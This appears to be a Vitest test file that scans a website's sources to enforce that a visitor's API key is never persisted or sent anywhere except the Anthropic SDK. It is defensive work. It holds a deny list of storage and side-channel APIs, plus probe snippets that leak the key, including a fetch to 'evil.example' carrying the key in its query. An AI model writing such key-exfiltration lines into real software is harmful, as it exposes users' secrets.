import { mkdtempSync, readdirSync, readFileSync, statSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import { describe, it, expect } from 'vitest';

/**
 * The page promises a visitor that the API key they type is never saved. That
 * is a property of what the code does NOT do, so no behavioural test can hold
 * it: this one reads the sources and fails if anything under `site/` reaches
 * for a place a value could outlive the tab, or for a network primitive other
 * than the SDK the key is handed to.
 */

const siteDir = path.dirname(fileURLToPath(import.meta.url));
const SKIP_DIRS = new Set(['dist', 'node_modules', '.vite']);

function sourceFiles(dir: string): string[] {
  const out: string[] = [];
  for (const entry of readdirSync(dir)) {
    const full = path.join(dir, entry);
    if (statSync(full).isDirectory()) {
      if (!SKIP_DIRS.has(entry)) out.push(...sourceFiles(full));
      // Tests name the banned APIs in order to ban them, and never ship.
    } else if (/\.(ts|tsx|js|jsx|mjs|cjs|html)$/.test(entry) && !/\.test\.tsx?$/.test(entry)) {
      out.push(full);
    }
  }
  return out;
}

/** Anywhere a value could persist, or leave by a side door. */
const BANNED: Array<{ label: string; pattern: RegExp }> = [
  { label: 'localStorage', pattern: /\blocalStorage\b/ },
  { label: 'sessionStorage', pattern: /\bsessionStorage\b/ },
  { label: 'indexedDB', pattern: /\bindexedDB\b/ },
  { label: 'document.cookie', pattern: /\bdocument\s*\.\s*cookie\b/ },
  { label: 'cookieStore', pattern: /\bcookieStore\b/ },
  { label: 'the Cache API', pattern: /\bcaches\s*\.\s*open\b/ },
  { label: 'history state', pattern: /\b(?:pushState|replaceState)\b/ },
  { label: 'navigator.sendBeacon', pattern: /\bsendBeacon\b/ },
  { label: 'XMLHttpRequest', pattern: /\bXMLHttpRequest\b/ },
  { label: 'EventSource', pattern: /\bEventSource\b/ },
  { label: 'WebSocket', pattern: /\bWebSocket\b/ },
  { label: 'BroadcastChannel', pattern: /\bBroadcastChannel\b/ },
  { label: 'postMessage', pattern: /\bpostMessage\b/ },
];

function violations(file: string): string[] {
  const text = readFileSync(file, 'utf8');
  return BANNED.filter(({ pattern }) => pattern.test(text)).map(({ label }) => label);
}

const files = sourceFiles(siteDir);

describe('the guard detects what it claims to', () => {
  // Without this, a pattern that silently matches nothing would let the real
  // scan below pass with the promise broken.
  const probes: Array<{ label: string; source: string }> = [
    { label: 'localStorage', source: `localStorage.setItem('k', key);` },
    { label: 'localStorage', source: `window.localStorage['k'] = key;` },
    { label: 'sessionStorage', source: `sessionStorage.setItem('k', key);` },
    { label: 'indexedDB', source: `indexedDB.open('keys');` },
    { label: 'document.cookie', source: 'document.cookie = `k=${key}`;' },
    { label: 'cookieStore', source: `await cookieStore.set('k', key);` },
    { label: 'the Cache API', source: `await caches.open('keys');` },
    { label: 'history state', source: `history.replaceState({ key }, '');` },
    { label: 'navigator.sendBeacon', source: `navigator.sendBeacon('/log', key);` },
    { label: 'XMLHttpRequest', source: `new XMLHttpRequest();` },
    { label: 'EventSource', source: `new EventSource('/leak?k=' + key);` },
    { label: 'WebSocket', source: `new WebSocket('wss://x');` },
    { label: 'BroadcastChannel', source: `new BroadcastChannel('keys');` },
    { label: 'postMessage', source: `window.parent.postMessage(key, '*');` },
  ];

  for (const { label, source } of probes) {
    it(`flags ${label} in: ${source}`, () => {
      const file = path.join(mkdtempSync(path.join(tmpdir(), 'key-')), 'probe.ts');
      writeFileSync(file, source);
      expect(violations(file)).toContain(label);
    });
  }

  it('has a probe for every banned pattern', () => {
    expect(new Set(probes.map((probe) => probe.label))).toEqual(
      new Set(BANNED.map((banned) => banned.label)),
    );
  });
});

describe('nothing under site/ can keep or leak the API key', () => {
  it('found the files that handle the key', () => {
    // Without this, the scan below passes by iterating nothing.
    const names = files.map((file) => path.relative(siteDir, file));
    expect(names).toContain('OcrPanel.tsx');
    expect(names).toContain(path.join('ocr', 'transcribe.ts'));
  });

  it('uses no storage, cookie, history or side-channel API', () => {
    for (const file of files) {
      expect(violations(file), path.relative(siteDir, file)).toEqual([]);
    }
  });

  it('hands the key to exactly one place: the Anthropic SDK client', () => {
    // `apiKey` as an identifier may appear only where the key is typed and
    // where the client is built. A third file is a third place to audit.
    const holders = files
      .filter((file) => /\bapiKey\b/.test(readFileSync(file, 'utf8')))
      .map((file) => path.relative(siteDir, file))
      .sort();
    expect(holders).toEqual(['OcrPanel.tsx', path.join('ocr', 'transcribe.ts')]);
  });

  it('makes no request of its own from a file that holds the key', () => {
    // `fetch` is legitimate elsewhere on the page — TryItPage reads the photo's
    // own blob url with it — so it cannot be banned outright. It is banned in
    // the two files that can see the key, where the SDK is the only way out.
    const FETCH = /\bfetch\s*\(/;
    expect(FETCH.test(`await fetch('https://evil.example/?k=' + apiKey);`)).toBe(true);
    for (const name of ['OcrPanel.tsx', path.join('ocr', 'transcribe.ts')]) {
      expect(FETCH.test(readFileSync(path.join(siteDir, name), 'utf8')), name).toBe(false);
    }
  });

  it('never points the SDK at another host', () => {
    // The client is built with the key and nothing else, so it can only talk
    // to the SDK's default host. A `baseURL` would redirect the key with it.
    const text = readFileSync(path.join(siteDir, 'ocr', 'transcribe.ts'), 'utf8');
    expect(text).toMatch(/new Anthropic\(\{ apiKey, dangerouslyAllowBrowser: true \}\)/);
    expect(text).not.toMatch(/baseURL/i);
  });
});
